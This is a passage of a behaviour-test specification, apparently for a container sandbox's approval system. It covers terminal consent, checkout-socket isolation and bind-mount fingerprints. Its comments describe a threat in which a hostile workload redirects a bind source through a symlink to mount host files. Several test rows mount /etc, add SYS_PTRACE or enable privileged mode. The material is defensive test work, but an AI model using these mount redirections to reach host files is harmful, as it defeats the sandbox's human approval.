      | Run does not enforce it yet: until it does, the startup scan is the only protection, and a host Unix socket created or swapped into the checkout after startup stays reachable. |
    And the review before its prompt does not say "late host sockets reachable"
    And it exits with code 0
    And the sole active approval is the exact candidate at generation "1" in protected host state
    And the checkout is unchanged and only approval state was written
    And no engine mutation or image acquisition was attempted

    Examples:
      | answer | inventory      | backend  | mechanism                                                |
      | ABI 9  | runc only      | landlock | Landlock ABI 9 or later                                  |
      | ABI 8  | runc and runsc | gvisor   | gVisor, the daemon's runsc runtime with host-uds none,   |

  # The status that follows the yes on the same terminal repeats the disclosure, so the second
  # table reads past the prompt.
  @wip @slice-43 @ID-APPROVAL-63 @local-engine-fixture
  Scenario: With neither backend, the review asks consent to late host sockets reachable and a yes records it
    Given an approval checkout and isolated host state
    And the approval host offers checkout sockets through kernel answer "ENOSYS" and runtime inventory "runc only"
    When bare approve runs at a terminal and receives "y" after the review
    Then the transcript shows all effective settings and offline restrictions before exactly one y/N prompt
    And the review before its prompt says, in this order:
      | text |
      | Checkout socket backend: neither |
      | late host sockets reachable: this host offers neither Landlock ABI 9 or later nor gVisor. |
      | The startup scan refuses host Unix sockets already in the checkout, but a host Unix socket created or swapped into the checkout after startup stays reachable from the worker. |
      | Approving records late host sockets reachable, and only the person at a terminal can give that consent. |
    And its standard output says, in this order:
      | text |
      | Approve these settings? y/N: |
      | approval matching |
      | Checkout socket backend: neither |
      | late host sockets reachable: this host offers neither Landlock ABI 9 or later nor gVisor. |
    And it exits with code 0
    And the sole active approval is the exact candidate at generation "1" in protected host state
    And the checkout is unchanged and only approval state was written

  # q-89: no fingerprint route consents to the weaker mode, whatever the approval state.
  @wip @slice-43 @ID-APPROVAL-64 @local-engine-fixture
  Scenario Outline: No fingerprint can consent to late host sockets reachable
    Given an approval checkout and isolated host state
    And the approval host offers checkout sockets through kernel answer "ENOSYS" and runtime inventory "runc only"
    And approval state is "<state>"
    When approve runs without a terminal with the independently calculated exact fingerprint and "<mode>"
    Then it reports approval problem "approve.terminal-required" with exit 1
    And its guidance names "itos container approve" and "terminal"
    And it never prompts or records approval
    And the approval checkout and host state are unchanged
    And no engine mutation or image acquisition was attempted

    Examples:
      | state    | mode                  |
      | missing  | plain                 |
      | missing  | --json                |
      | missing  | inherited ITOS_JSON=1 |
      | matching | --json                |
      | changed  | --json                |

  # Today's confirmation-required fix offers "--fingerprint <value>"; for a candidate with neither
  # backend it names only the terminal form, as it does for network and credential grants.
  @wip @slice-43 @ID-APPROVAL-65 @local-engine-fixture
  Scenario Outline: Approval of late host sockets reachable without both review terminals names only the terminal route
    Given an approval checkout and isolated host state
    And the approval host offers checkout sockets through kernel answer "ABI 8" and runtime inventory "runc only"
    When approve runs at a terminal in "<mode>" with streams "<streams>"
    Then it reports approval problem "approve.confirmation-required" with exit 1
    And its guidance names "itos container approve" and "terminal"
    And its guidance does not name "--fingerprint"
    And it never prompts or records approval
    And the approval checkout and host state are unchanged

    Examples:
      | mode                  | streams                           |
      | plain                 | redirected stdin and stdout       |
      | plain                 | terminal stdin, redirected stdout |
      | --json                | terminal stdin and stdout         |
      | inherited ITOS_JSON=1 | terminal stdin and stdout         |

  # The host can lose or gain a backend while the person reads. The fresh inspection after the
  # yes detects again; a selection that changed, or a detection that now fails, publishes nothing.
  @wip @slice-43 @ID-APPROVAL-66 @local-engine-fixture
  Scenario Outline: Consent cannot approve a checkout socket selection that changed while the review was visible
    Given an approval checkout and isolated host state
    And the approval host offers checkout sockets through kernel answer "<answer>" and runtime inventory "<inventory>"
    When terminal approve shows its review, the fixture changes "<change>", and then answers yes
    Then it reports terminal approval refusal "approve.changed" with exit 1
    And no approval record or frozen input is produced
    And the approval checkout and host state are unchanged

    Examples:
      | answer | inventory      | change                                                                    |
      | ABI 9  | runc and runsc | the kernel's Landlock answer to ABI 8                                     |
      | ABI 9  | runc only      | the kernel's Landlock answer to ENOSYS                                    |
      | ABI 8  | runc and runsc | the runtime inventory to runc only                                        |
      | ABI 8  | runc only      | the kernel's Landlock answer to ABI 9                                     |
      | ABI 9  | runc only      | the kernel's Landlock answer to EPERM                                     |

  # "nothing" is an approval recorded before this slice. Its last row is the older approval that
  # slice-44's run comparison builds on.
  @wip @slice-43 @ID-APPROVAL-67 @local-engine-fixture
  Scenario Outline: A changed checkout socket selection, or an approval that bound none, needs a new approval
    Given an approval checkout and isolated host state
    And a seeded matching approval at generation "1" that bound checkout sockets "<prior>"
    And the approval host then offers checkout sockets through kernel answer "<answer>" and runtime inventory "<inventory>"
    When itos-container runs with "doctor --json"
    Then doctor reports the independently calculated fingerprint and complete effective settings
    And doctor reports approval "changed" and names "itos container approve"
    And its approval differences are exactly "/checkout_sockets" with the prior and current values
    And it exits with code 0
    And the active approval bytes and generation are unchanged

    Examples:
      | prior    | answer | inventory      |
      | landlock | ABI 8  | runc and runsc |
      | landlock | ENOSYS | runc only      |
      | gvisor   | ABI 9  | runc only      |
      | neither  | ABI 8  | runc and runsc |
      | nothing  | ABI 9  | runc only      |
      | nothing  | ENOSYS | runc only      |

  @wip @slice-43 @ID-APPROVAL-68 @local-engine-fixture
  Scenario Outline: Re-approval reviews the old and new checkout socket binding before replacing the active record
    Given an approval checkout and isolated host state
    And a seeded matching approval at generation "7" that bound checkout sockets "<prior>"
    And the approval host then offers checkout sockets through kernel answer "<answer>" and runtime inventory "<inventory>"
    When bare approve runs at a terminal and receives " YES " after the review
    Then the transcript shows differences "/checkout_sockets" with old and new values before exactly one y/N prompt
    And the review before its prompt says, in this order:
      | text |
      | Checkout socket backend: <current> |
    And the sole active approval is the exact candidate at generation "8" in protected host state
    And it exits with code 0

    Examples:
      | prior    | answer | inventory      | current  |
      | landlock | ENOSYS | runc only      | neither  |
      | gvisor   | ABI 9  | runc only      | landlock |
      | nothing  | ABI 8  | runc and runsc | gvisor   |

  # A failed detection carries no backend (T-64), so it can neither be shown as one nor become
  # consent to the weaker mode. Each row would read as neither or gvisor if a failure were taken
  # for an answer: the first stops even with runsc registered.
  @wip @slice-43 @ID-APPROVAL-69 @local-engine-fixture
  Scenario Outline: A checkout socket detection that fails never reaches review or consent
    Given an approval checkout and isolated host state
    And the approval host offers checkout sockets through kernel answer "<answer>" and runtime inventory "<inventory>"
    When bare approve runs at a terminal and receives "y" after the review
    Then it reports a checkout socket prerequisite problem without showing a review or prompting
    And no approval record or frozen input is produced
    And the approval checkout and host state are unchanged

    Examples:
      | answer     | inventory                     |
      | EPERM      | runc and runsc                |
      | ABI 0      | runc and runsc                |
      | ABI 8      | unidentified runsc            |
      | ENOSYS     | runsc permitting host sockets |
      | EOPNOTSUPP | missing inventory             |

  # Protected storage, project separation and supersession.
  @slice-4 @ID-APPROVAL-16 @local-engine-fixture
  Scenario Outline: A clone cannot use the approval of a project its caller did not name
    Given two approval checkouts named "one/project" and "two/project" in isolated host state
    And a seeded matching approval for the first checkout
    And the second checkout has "<copy>"
    When doctor inspects the second checkout as JSON
    Then it reports the second checkout's independent fingerprint and approval "<status>"
    And the first checkout's approval remains unchanged
    And no approval record or frozen input is produced

    Examples:
      | copy                                                     | status  |
      | no copied record                                         | missing |
      | a copied approval inside its writable checkout            | missing |
      | the first record copied to the second project's host path | invalid |

  # Slice-102: a clone is approved through the project its caller names (the person, 2026-12-08,
  # "ok agreed on all 4"; docs/charter.md, "A clone is approved through the project its caller
  # names"). A caller that runs each command in a fresh clone passes --project <absolute path of
  # the main clone> to run, approve and doctor. This adds no guard and weakens none: the flag comes
  # from the caller's own command line, which slice-97's hostile workload cannot set, and a
  # changed setting still needs a new terminal yes (ID-APPROVAL-115). Nothing recognises a clone
  # by itself, and ID-APPROVAL-16 is titled "A clone cannot use the approval of a project its caller did not name".
  # Decided by the owner and not re-decided here: (a) the named path passes the same inspection as
  # the command's own checkout (readiness/disk/checkout.go, Pin and Inspect) or the command is a
  # usage error, exit 2, saying "--project must be the absolute path of a checkout" (ID-APPROVAL-112); without the flag
  # the project is the command's own checkout, as today. (b) The approval record stays keyed by the
  # named main clone through the project key's current mechanics (path, device and inode of root and
  # .git, as internal/engine/approval/canonical/json.go computes them today); slice-87 is still
  # in progress and owns dropping the device, so this spec neither adds nor removes any device
  # field and no scenario names one. (c) The canonical settings go from schema 1 to schema 2
  # (ID-APPROVAL-117): the checkout member leaves the fingerprint and stays in the project key
  # only; mergedConfiguration.configFilePath is left out; in every string of the bound
  # configuration the checkout root becomes one fixed token and the container workspace folder a
  # second; a local feature is bound by its path relative to the checkout root and its content
  # digest, never its resolved path. Each project needs one new terminal yes.
  # (d) ${localWorkspaceFolderBasename} cannot be made location-free: a configuration using it gets
  # one fingerprint per base name, said in docs/CONFIG.md (ID-APPROVAL-116).
  # Drafter's decisions: the root and the workspace folder are replaced only where they stand as a
  # whole path: not preceded by a path character (every character except space, tab, newline and
  # , ; : = " ' ` | & ( ) < >, so letters, digits, "." "_" "-" "+" "~" "/" and non-ASCII text all
  # continue a name), and followed
  # by the end of the string, a delimiter such as "," ":" ";" space or a quote, or "/" with a remainder
  # (up to the next delimiter) that never leaves the root through a parent component. Every other character, such as "+" or
  # "~", continues the name, so "<root>+secrets" and "<root>/../sibling" stay literal. So the
  # source in the CLI's comma-delimited mount strings ("type=bind,source=<root>/src/lib,target=...")
  # is normalized, while "<root>-other" and a path outside the root stay literal, and a real change
  # beside the path (the target, an option, the subpath) still changes the fingerprint
  # (ID-APPROVAL-111 holds every row of that). Merged configuration shapes are the real CLI's:
  # "mounts" is an array of such strings and "workspaceMount" one string. A "clone" in a Given is a copy of the checkout's
  # committed files at another absolute path with its own .git; the fixture makes it with git
  # clone --no-local, as the real-CLI row does.
  # Fixture handoff, all NEW steps: "two clones <a> and <b> of the approval checkout" copies the
  # approval checkout's tree to two other paths (base names as named, "one/project" style as in
  # ID-APPROVAL-16) and the fake CLI's merged configuration then holds each one's own root, workspace
  # folder, configFilePath and feature path where a row says so; "the devcontainer CLI reports
  # <member> holding the clone's <location>" sets a string member to that clone's own value, as the
  # real CLI does. In a command's arguments, {main} stands for the absolute path of the named main
  # clone. "approval state for the main clone is matching" seeds the independent oracle's record
  # for the main clone, keyed by the main clone's project, as "a seeded matching approval for the
  # first checkout" does.
  # Red first: today every row passes --project, which every command refuses as an unknown flag
  # (exit 2); ID-APPROVAL-109, -113, -114 and -115 fail at their first Then that reads the outcome,
  # ID-APPROVAL-110, -111 and -116 at their first fingerprint comparison, ID-APPROVAL-112 at its
  # standard error naming "--project" (today's usage message names the flag as unknown, not as a
  # bad path; the row's checks differ only by what the flag is given, see its comment), and
  # ID-APPROVAL-117 at "approval changed" (today the version-1 record matches).
  @slice-102 @ID-APPROVAL-109 @local-engine-fixture
  Scenario: A clone that names the main clone as its project uses the main clone's approval
    Given two clones "main/project" and "clone/project" of the approval checkout in isolated host state
    And the devcontainer CLI reports "configFilePath" holding the clone's own location
    And a seeded matching approval for the main clone
    When doctor inspects the clone with "doctor --project {main} --json"
    Then doctor reports the independently calculated fingerprint and complete effective settings
    And its approval status is "matching"
    And its fingerprint equals the main clone's fingerprint
    And the main clone's approval remains unchanged
    And no approval record or frozen input is produced
    And it exits with code 0

  @slice-102 @ID-APPROVAL-110 @local-engine-fixture
  Scenario Outline: Nothing that is a clone's own location reaches the fingerprint
    Given two clones "main/project" and "clone/project" of the approval checkout in isolated host state
    And the devcontainer CLI merges "<member>" as <value> of each clone, where {root}, {workspace} and {config} are that clone's own checkout root, container workspace folder and configuration file path
    When doctor inspects the main clone and the clone with "doctor --project {main} --json"
    Then both inspections report the same fingerprint
    And neither inspection's effective settings hold a checkout member
    And the clone's effective settings hold <held>

    Examples:
      | member          | value                                                          | held                                                                             |
      | containerEnv    | {"ROOT": "{root}"}                                              | the value "<checkout root>" at /devcontainer/configuration/containerEnv/ROOT     |
      | containerEnv    | {"LIB": "{root}/src/lib"}                                       | the value "<checkout root>/src/lib" there                                         |
      | mounts          | ["type=bind,source={root}/src/lib,target=/opt/lib"]             | the string "type=bind,source=<checkout root>/src/lib,target=/opt/lib"             |
      | mounts          | ["type=bind,source={root},target=/opt/all,readonly"]            | the string "type=bind,source=<checkout root>,target=/opt/all,readonly"            |
      | workspaceMount  | "source={root},target={workspace},type=bind"                    | the string "source=<checkout root>,target=<workspace folder>,type=bind"           |
      | workspaceFolder | "{workspace}"                                                   | the value "<workspace folder>"                                                    |
      | configFilePath  | "{config}"                                                      | no configFilePath member                                                          |

  @slice-102 @ID-APPROVAL-111 @local-engine-fixture
  Scenario Outline: A real settings change still changes the fingerprint after the location is normalized
    Given two clones "main/project" and "clone/project" of the approval checkout in isolated host state
    And the devcontainer CLI merges "mounts" as ["type=bind,source={root}/src/lib,target=/opt/lib"] of each clone, where {root} is that clone's own checkout root
    And a seeded matching approval for the main clone
    When doctor inspects the main clone and the clone with "doctor --project {main} --json" after the edit "<edit>" to the clone alone
    Then the two fingerprints differ only at "<pointer>"
    And the clone's approval status named by "--project {main}" is "changed"

    Examples:
      | edit                                                           | pointer                                  |
      | add "--cap-add=SYS_PTRACE" to runArgs                          | /devcontainer/configuration/runArgs      |
      | set privileged to true                                         | /devcontainer/configuration/privileged   |
      | change the mount's target to "/opt/other"                      | /devcontainer/configuration/mounts       |
      | add ",readonly" after the mount's target                       | /devcontainer/configuration/mounts       |
      | write "type=bind,source={root}-other/src/lib,target=/opt/lib"  | /devcontainer/configuration/mounts       |
      | write "type=bind,source=/etc,target=/opt/lib"                  | /devcontainer/configuration/mounts       |
      | write "type=bind,source={root}/src/other,target=/opt/lib"      | /devcontainer/configuration/mounts       |
      | write the main clone's root as the mount's source              | /devcontainer/configuration/mounts       |
      | change a byte of the local feature's install.sh                | /devcontainer/features                   |
      | move the local feature to another folder in the checkout       | /devcontainer/features                   |

  # A mount's source is one whole path to the end of its field: a string mount's source or src field
  # as the CSV it is (a double quoted field keeps its commas), or an object mount's source or src.
  # Commas, spaces and parentheses inside it never end it before a parent component, and a name that
  # only continues the root, as "<root>,sibling" in an object, is another path. So the same spelling
  # in the main clone and in the clone names two different host paths, the fingerprints differ at the
  # mounts and the named main clone's approval reads changed. "write X in both clones" writes X as the
  # one mount of each clone, {root} being that clone's own root, and seeds the main clone's approval
  # again. Controls that stay shared (a source below the root with commas, spaces or parentheses, a
  # quoted source) are held by the canonical package's unit tests and by the oracle's own.
  # Red first: today the root is replaced where the scan stops at the first delimiter, so both clones
  # report one fingerprint and the second Then fails.
  @slice-102 @ID-APPROVAL-120 @local-engine-fixture
  Scenario Outline: A mount source that leaves the clone stays literal whatever its fields hold
    Given two clones "main/project" and "clone/project" of the approval checkout in isolated host state
    And the devcontainer CLI merges "mounts" as ["type=bind,source={root}/src/lib,target=/opt/lib"] of each clone, where {root} is that clone's own checkout root
    And a seeded matching approval for the main clone
    When doctor inspects the main clone and the clone with "doctor --project {main} --json" after the edit "<edit>" to the clone alone
    Then the two fingerprints differ only at "/devcontainer/configuration/mounts"
    And the clone's approval status named by "--project {main}" is "changed"

    Examples:
      | edit                                                                                     |
      | write "type=bind,source={root}/a b/../../x,target=/opt/lib" in both clones               |
      | write "type=bind,source={root}/a (b)/../../x,target=/opt/lib" in both clones             |
      | write "type=bind,"source={root},x",target=/opt/lib" in both clones                       |
      | write "type=bind,"source={root}/a,b/../../x",target=/opt/lib" in both clones             |
      | write "{"type":"bind","source":"{root},sibling","target":"/opt/lib"}" in both clones     |
      | write "{"type":"bind","source":"{root}/a,b/../../x","target":"/opt/lib"}" in both clones |

  # A bind source below the checkout follows the checkout's own links (#181, threat model approved
  # 2026-12-14). Protected: host files outside the checkout. Attacker: a hostile workload or clone
  # that turns a bind source such as ${localWorkspaceFolder}/shared into a link, so the approved
  # text mounts other host files, possibly read-write. For every bind source at or below the
  # checkout root, in mounts, workspaceMount or a --mount or --volume of runArgs, the approval records
  # where it resolves with every link followed (member /devcontainer/mountSources), and the run
  # mounts that resolved location. Resolved below the root it is recorded relative to the root, so
  # clones with the same layout share one approval; resolved elsewhere it is recorded as the
  # absolute path. Shared as an ordinary folder and shared as a link to src/lib are different
  # locations, each needing its own approval. File content below a source is not bound, and a
  # source outside the root to begin with is an explicit host mount, unchanged and accepted. No
  # other guard.
  # Red first: today links change nothing, so the last Then of each scenario fails.
  @slice-102 @ID-APPROVAL-123 @local-engine-fixture
  Scenario Outline: A link that redirects a bind source needs a new approval wherever the source is written
    Given two clones "main/project" and "clone/project" of the approval checkout in isolated host state
    And each clone's devcontainer.json and merged configuration bind "<source>", where {root} is that clone's own checkout root
    And in each clone shared is a link to "src/lib"
    And the person approves the main clone at a terminal
    When doctor inspects the main clone and the clone with "doctor --project {main} --json"
    Then both inspections report the same fingerprint
    And the clone's approval status named by "--project {main}" is "matching"
    When doctor inspects the main clone and the clone with "doctor --project {main} --json" after the edit "change a byte of a file in shared" to the clone alone
    Then both inspections report the same fingerprint
    And the clone's approval status named by "--project {main}" is "matching"
    When doctor inspects the main clone and the clone with "doctor --project {main} --json" after the edit "make shared a link to <redirect>" to the clone alone
    Then the two fingerprints differ only at "/devcontainer/mountSources"
    And the clone's approval status named by "--project {main}" is "changed"

    Examples:
      | source                                                                   | redirect                           |
      | mounts: type=bind,source={root}/shared,target=/opt/shared                 | "src/other"                        |
      | mounts: {"type":"bind","source":"{root}/shared","target":"/opt/shared"}   | a host folder outside the checkout |
      | workspaceMount: type=bind,source={root}/shared,target=/workspaces/shared  | a host folder outside the checkout |
      | runArgs: --mount=type=bind,source={root}/shared,target=/opt/shared        | a host folder outside the checkout |
      | runArgs: --volume={root}/shared:/opt/shared                                   | "src/other"                        |

  # Run holds the same line. The clone's ordinary shared/ is approved through the main clone and
  # mounted as it is, an explicit host mount beside it is accepted unchanged; a link made after
  # approval stops the run before up, and the person's new yes makes the up receive the resolved
  # location.
  @slice-102 @ID-APPROVAL-124 @local-engine-fixture
  Scenario: A run mounts the resolved location the person approved and stops at a link made after
    Given two clones "main/project" and "clone/project" of the approval checkout in isolated host state
    And a local Engine API fixture that lists and removes containers by label
    And each clone's devcontainer.json binds "type=bind,source=${localWorkspaceFolder}/shared,target=/opt/shared" and "type=bind,source={host},target=/opt/host", where {host} is a folder outside both clones
    And a seeded matching approval for the main clone
    When itos-container runs in the clone with "run --project {main} -- true"
    Then it exits with code 0
    And the devcontainer CLI was called as "up" with the mount sources "${localWorkspaceFolder}/shared" at "/opt/shared" and "{host}" at "/opt/host"
    When in the clone shared is made a link to a host folder outside the checkout
    And itos-container runs in the clone with "run --project {main} -- true"
    Then run refuses approval "changed" with exit 77 and names "itos container approve"
    And its error output says "run approval changed at /devcontainer/mountSources;"
    And the devcontainer CLI was never called as "up" or "exec" after the link was made
    When approve runs at a terminal in the clone with "approve --project {main}" and receives "y" after the review
    And itos-container runs in the clone with "run --project {main} -- true"
    Then it exits with code 0
    And the devcontainer CLI was called as "up" with the mount sources "{the folder shared links to}" at "/opt/shared" and "{host}" at "/opt/host"

  # The run mounts the approved place in every form the configuration can hold a source (#181).
  # A --volume cannot name a source that holds a colon, so it is run as the equivalent --mount:
  # the same target, "ro" as readonly, a propagation as bind-propagation, "rw" as nothing. A bind
  # source that only the image's metadata or a feature contributes is not in devcontainer.json, and
  # the CLI keeps the last mount of a target with the configuration's own last, so the run adds a
  # mount of that target with the approved source and every other field as the merged one holds it.
  # Red first: today the first Then of the link half fails, as the generated file still mounts the
  # link.
  @slice-102 @ID-APPROVAL-125 @local-engine-fixture
  Scenario Outline: A volume whose approved place holds a colon is mounted through the equivalent mount
    Given two clones "main/project" and "clone/project" of the approval checkout in isolated host state
    And a local Engine API fixture that lists and removes containers by label
    And each clone's devcontainer.json holds the runArg "--volume=${localWorkspaceFolder}/shared:/opt/shared<options>"
    And a seeded matching approval for the main clone
    When itos-container runs in the clone with "run --project {main} -- true"
    Then it exits with code 0
    And the generated runArgs hold "--volume=${localWorkspaceFolder}/shared:/opt/shared<options>"
    When in the clone shared is made a link to a host folder whose name holds a colon
    And approve runs at a terminal in the clone with "approve --project {main}" and receives "y" after the review
    And itos-container runs in the clone with "run --project {main} -- true"
    Then it exits with code 0
    And the generated runArgs hold "--mount=type=bind,source={the folder shared links to},target=/opt/shared<mount options>"
    And the generated runArgs hold no volume of shared

    Examples:
      | options     | mount options                       |
      | :ro         | ,readonly                           |
      |             |                                     |
      | :rw         |                                     |
      | :ro,rshared | ,readonly,bind-propagation=rshared  |

  @slice-102 @ID-APPROVAL-126 @local-engine-fixture
  Scenario: A source that only the merged metadata holds is mounted at the approved place
    Given two clones "main/project" and "clone/project" of the approval checkout in isolated host state
    And a local Engine API fixture that lists and removes containers by label
    And each clone's devcontainer.json binds "type=bind,source={host},target=/opt/host" and "type=bind,source={host},target=/opt/other", where {host} is a folder outside both clones
    And each clone's merged configuration also holds the bind mount "type=bind,source={root}/shared,target=/opt/shared,readonly" that devcontainer.json does not
    And a seeded matching approval for the main clone
    When itos-container runs in the clone with "run --project {main} -- true"
    Then it exits with code 0
    And the generated mounts hold no mount at "/opt/shared"
    When in the clone shared is made a link to a host folder outside the checkout
    And approve runs at a terminal in the clone with "approve --project {main}" and receives "y" after the review
    And itos-container runs in the clone with "run --project {main} -- true"
    Then it exits with code 0
    And the generated mounts hold "type=bind,source={the folder shared links to},target=/opt/shared,readonly"
    And the generated mounts hold "type=bind,source={host},target=/opt/host"

  # A mount that only the merged metadata holds keeps its text when the run restores it from the
  # approval: a literal "<checkout root>" or "<workspace folder>" stays the text it is, with one
  # more "<" in the approval, while the real location the root stands for becomes the clone's own.
  # Red first: today the run expands the literal token to the checkout's path.
  @slice-102 @ID-APPROVAL-132 @local-engine-fixture
  Scenario Outline: A literal location token in a mount the metadata holds is mounted as written
    Given two clones "main/project" and "clone/project" of the approval checkout in isolated host state
    And a local Engine API fixture that lists and removes containers by label
    And each clone's devcontainer.json binds "type=bind,source={host},target=/opt/host" and "type=bind,source={host},target=/opt/other", where {host} is a folder outside both clones
    And each clone's merged configuration also holds the bind mount "type=bind,source={root}/shared,target=<target>" that devcontainer.json does not
    And a seeded matching approval for the main clone
    When in the clone shared is made a link to a host folder outside the checkout
    And approve runs at a terminal in the clone with "approve --project {main}" and receives "y" after the review
    And itos-container runs in the clone with "run --project {main} -- true"
    Then it exits with code 0
    And the generated mounts hold "type=bind,source={the folder shared links to},target=<target>"
    And the generated mounts hold "type=bind,source={host},target=/opt/host"

    Examples:
      | target                    |
      | /opt/<checkout root>      |
      | /opt/<workspace folder>   |
      | /opt/<<checkout root>>    |
      | /opt/<<<workspace folder> |

  # A literal "<" right before the real checkout path is not a token: the approval tells a run of
  # literal brackets from the one "<" of a real token, so a mount the metadata holds is mounted at
  # the literal brackets and the clone's own checkout path, and never at the literal token text.
  # Red first: today the run mounts "<checkout root>" as the text of the target.
  @slice-102 @ID-APPROVAL-133 @local-engine-fixture
  Scenario Outline: A literal bracket before the checkout path is kept beside the path
    Given two clones "main/project" and "clone/project" of the approval checkout in isolated host state
    And a local Engine API fixture that lists and removes containers by label
    And each clone's devcontainer.json binds "type=bind,source={host},target=/opt/host" and "type=bind,source={host},target=/opt/other", where {host} is a folder outside both clones
    And each clone's merged configuration also holds the bind mount "type=bind,source={root}/shared,target=<target>" that devcontainer.json does not
    And a seeded matching approval for the main clone
    When in the clone shared is made a link to a host folder outside the checkout
    And approve runs at a terminal in the clone with "approve --project {main}" and receives "y" after the review
    And itos-container runs in the clone with "run --project {main} -- true"
    Then it exits with code 0
    And the generated mounts hold "type=bind,source={the folder shared links to},target=<generated>"
    And the generated mounts hold "type=bind,source={host},target=/opt/host"

    Examples:
      | target                                | generated                       |
      | /opt/<{root}                          | /opt/<{clone}                   |
      | /opt/<<{root}/x                       | /opt/<<{clone}/x                |
      | /opt/<checkout root><{root}           | /opt/<checkout root><{clone}    |
      | /opt/<<checkout root>{root}           | /opt/<<checkout root>{clone}    |

  # Every shape in which devcontainer.json holds a bind source gets the approved place (#181): a mount
  # string or object, workspaceMount (which the run replaces with its own bind of the checkout, so
  # the file's is never mounted), and the --mount, --volume and -v of runArgs, joined by "=" or with
  # the value as the next argument. Each row links shared as the column says, the person approves the
  # main clone, and a run of the clone mounts the place. A link to "src/lib" is below the checkout
  # and mounts that folder of the clone that is run. Only the source field changes: the other fields
  # keep their spelling, quotes included, and a place that needs quoting is quoted.
  @slice-102 @ID-APPROVAL-127 @local-engine-fixture
  Scenario Outline: A run mounts the approved place of a source in every shape of mount the file holds
    Given two clones "main/project" and "clone/project" of the approval checkout in isolated host state
    And a local Engine API fixture that lists and removes containers by label
    And each clone's devcontainer.json and merged configuration hold "<member>" as <value>, where ${localWorkspaceFolder} is that clone's own checkout root
    And in each clone shared is a link to <link>
    And the person approves the main clone at a terminal
    When itos-container runs in the clone with "run --project {main} -- true"
    Then it exits with code 0
    And the generated <member> hold "<generated>"

    Examples:
      | member         | value                                                                                                     | link                                                   | generated                                                   |
      | mounts         | ["type=bind,source=${localWorkspaceFolder}/shared,target=/opt/shared"]                                    | "src/lib"                                              | type=bind,source={the folder shared links to},target=/opt/shared |
      | mounts         | ["type=bind,source=${localWorkspaceFolder}/./x/../shared/,target=/opt/shared"]                            | "src/lib"                                              | type=bind,source={the folder shared links to},target=/opt/shared |
      | mounts         | ["\"type=bind\",\"source=${localWorkspaceFolder}/shared\",target=\"/opt/a\"\"b\",readonly"]               | "src/lib"                                              | "type=bind",source={the folder shared links to},target="/opt/a""b",readonly |
      | mounts         | ["type=bind,\"source=${localWorkspaceFolder}/shared\",\"target=/opt/a\"\"b\",readonly"]                | "src/lib"                                              | type=bind,source={the folder shared links to},"target=/opt/a""b",readonly |
      | mounts         | ["type=volume,source=cache,target=/opt/cache","type=bind,source=${localWorkspaceFolder}/shared,target=/opt/shared"] | "src/lib"                                  | type=bind,source={the folder shared links to},target=/opt/shared |
      | mounts         | ["type=bind,source=${localWorkspaceFolder}/shared,\"target=/opt/a\"b\""]                                 | "src/lib"                                              | type=bind,source={the folder shared links to},"target=/opt/a"b" |
      | mounts         | ["type=bind,\"source=${localWorkspaceFolder}/shared\",target=/opt/shared"]                               | a host folder named "slice-102-host,two"               | type=bind,"source={the folder shared links to}",target=/opt/shared |
      | mounts         | [{"type":"bind","source":"${localWorkspaceFolder}/shared","target":"/opt/shared"}]                         | "src/lib"                                              | {"type":"bind","source":"{the folder shared links to}","target":"/opt/shared"} |
      | mounts         | [{"type":"bind","src":"${localWorkspaceFolder}/shared","target":"/opt/shared"}]                            | a host folder named "slice-102-host,two"               | type=bind,"source={the folder shared links to}",target=/opt/shared |
      | mounts         | [{"type":"bind","source":"${localWorkspaceFolder}/shared","target":"/opt/shared"}]                         | a host folder named "slice-102-host,two"               | type=bind,"source={the folder shared links to}",target=/opt/shared |
      | workspaceMount | "type=bind,source=${localWorkspaceFolder}/shared,target=/workspaces/shared"                               | "src/lib"                                              | type=bind,source={clone},target=/workspace                  |

  @slice-102 @ID-APPROVAL-128 @local-engine-fixture
  Scenario Outline: A run mounts the approved place of a source in every spelling of the run arguments
    Given two clones "main/project" and "clone/project" of the approval checkout in isolated host state
    And a local Engine API fixture that lists and removes containers by label
    And each clone's devcontainer.json and merged configuration hold "runArgs" as <value>, where ${localWorkspaceFolder} is that clone's own checkout root
    And in each clone shared is a link to <link>
    And the person approves the main clone at a terminal
    When itos-container runs in the clone with "run --project {main} -- true"
    Then it exits with code 0
    And the generated runArgs hold "<first>" then "<second>"

    Examples:
      | value                                                                                                   | link                                         | first                                                                                     | second                                                                          |
      | ["--mount=type=bind,source=${localWorkspaceFolder}/shared,target=/opt/shared"]                           | "src/lib"                                    | --mount=type=bind,source={the folder shared links to},target=/opt/shared                  |                                                                                 |
      | ["--mount","type=bind,source=${localWorkspaceFolder}/shared,target=/opt/shared"]                         | "src/lib"                                    | --mount                                                                                   | type=bind,source={the folder shared links to},target=/opt/shared                |
      | ["--env=ROOT=${localWorkspaceFolder}/shared","--mount=type=bind,source=${localWorkspaceFolder}/shared,target=${localWorkspaceFolder}/shared"] | "src/lib" | --env=ROOT=${localWorkspaceFolder}/shared                                                 | --mount=type=bind,source={the folder shared links to},target=${localWorkspaceFolder}/shared |
      | ["-v","${localWorkspaceFolder}/shared:/opt/shared:ro"]                                                  | "src/lib"                                    | -v                                                                                        | {the folder shared links to}:/opt/shared:ro                                     |
      | ["-v=${localWorkspaceFolder}/shared:/opt/shared"]                                                       | "src/lib"                                    | -v={the folder shared links to}:/opt/shared                                               |                                                                                 |
      | ["--volume=${localWorkspaceFolder}/shared:/opt/shared:ro"]                                              | a host folder named "slice-102-host,two"     | --volume={the folder shared links to}:/opt/shared:ro                                      |                                                                                 |
      | ["-v","${localWorkspaceFolder}/shared:/opt/shared:ro,rshared"]                                          | a host folder named "slice-102-host:two"     | --mount                                                                                   | type=bind,source={the folder shared links to},target=/opt/shared,readonly,bind-propagation=rshared |
      | ["--volume","${localWorkspaceFolder}/shared:/opt/shared:delegated"]                                     | a host folder named "slice-102-host:two"     | --mount                                                                                   | type=bind,source={the folder shared links to},target=/opt/shared,consistency=delegated |
      | ["--volume=${localWorkspaceFolder}/shared:/opt/shared:ro","--volume=/etc:/opt/etc:ro"]               | "src/lib"                                    | --volume={the folder shared links to}:/opt/shared:ro                                      | --volume=/etc:/opt/etc:ro                                                       |
      | ["-v=${localWorkspaceFolder}/shared:/opt/shared:slave"]                                                 | a host folder named "slice-102-host:two"     | --mount=type=bind,source={the folder shared links to},target=/opt/shared,bind-propagation=slave |                                                                         |

  # Three more rules of the same guard (#181 reviews). A configuration that holds the text
  # "<checkout root>" or "<workspace folder>" is not one that holds the root or the workspace
  # folder: the settings write a literal token with one more "<", so a literal and the location it
  # looks like never share a fingerprint. A bind source that is a link to a place that does not exist
  # binds that place, the missing part of it included. And a source in runArgs (--mount, --volume
